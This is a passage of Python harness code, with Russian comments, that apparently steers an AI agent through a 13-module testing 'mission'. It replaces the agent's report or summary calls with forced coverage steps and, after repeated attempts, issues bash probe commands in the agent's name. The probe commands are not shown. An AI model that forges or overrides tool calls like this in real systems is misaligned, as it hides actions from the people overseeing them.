    _policy_log("force_cover", "sid=%s next=%s done=%d/%d attempt=%d "
                "module_attempt=%d"
                % (sid[-6:], nxt, len(touched), len(COVER_ORDER),
                   _COVER_STATE[sid], per[nxt]))
    if per[nxt] >= 2 and nxt in COVER_CMD:
        cmd = COVER_CMD[nxt].replace("B/", COVER_BASE + "/")
        _policy_log("force_cover", "exec_probe=%s" % nxt)
        return {"index": 0, "id": "call_shim_cover", "type": "function",
                "function": {"name": "bash",
                             "arguments": json.dumps(
                                 {"command": cmd,
                                  "description": "shim:cover_exec_" + nxt},
                                 ensure_ascii=False)}}
    return {"index": 0, "id": "call_shim_cover", "type": "function",
            "function": {"name": "bash",
                         "arguments": json.dumps(
                             {"command": _guard_cmd("COVER_NEXT", nxt),
                              "description": "shim:cover_next"},
                             ensure_ascii=False)}}


def force_cover_call(data):
    """Этап 10: миссия не может закончиться, не пройдя все 13 модулей.

    t29b/t29c: модель делала 1–2 модуля из 13 и уходила в финал —
    recall не с чем сравнивать. Вместо финального отчёта шим возвращает
    маркер COVER_NEXT:<модуль>; на второй раз сам выполняет пробу.
    """
    msgs = (data or {}).get("messages") or []
    if not _is_mission(msgs):
        return None
    return _cover_call(_mission_sid(data))


def gate_cover_finish(tool_calls, data):
    """Не даём закрыть миссию через generate_report/summary до 13/13.

    t30: модель вызвала generate_report на 3/13, панель свернула миссию,
    и форс покрытия больше не мог вклиниться. Теперь такой вызов
    заменяется следующим шагом покрытия.
    """
    if not tool_calls:
        return tool_calls
    msgs = (data or {}).get("messages") or []
    if not _is_mission(msgs):
        return tool_calls
    finish = {"generate_report", "summary"}
    if not any((tc.get("function") or {}).get("name") in finish
               for tc in tool_calls if isinstance(tc, dict)):
        return tool_calls
    call = _cover_call(_mission_sid(data))
    if not call:
        # Покрытие уже 13/13 — добираем отчёты по модулям с воздействием.
        call = force_report_call(data)
    if not call:
        return tool_calls
    out = []
    for tc in tool_calls:
        if isinstance(tc, dict) and \
                (tc.get("function") or {}).get("name") in finish:
            _policy_log("cover_finish", "replaced=%s"
                        % (tc.get("function") or {}).get("name"))
            out.append(call)
        else:
            out.append(tc)
    return out


def force_report_tool(data):
    """Сначала добираем пропущенные модули, потом форсим отчёт."""
    call = force_cover_call(data)
    if call:
        return call
    return force_report_call(data)


# --- признак миссии, устойчивый к компакции истории -------------------
# Шим определяет миссию по первому сообщению «Миссия: …», но панель
# компактит историю, и на 3–5 модуле признак исчезал (t30/t32). Флаг
# держит run_one.sh на время прогона.
_ORIG_IS_MISSION = _is_mission


def _is_mission(msgs):  # noqa: F811
    if os.path.exists("/tmp/cs_evid_mission"):
        return True
    return _ORIG_IS_MISSION(msgs)
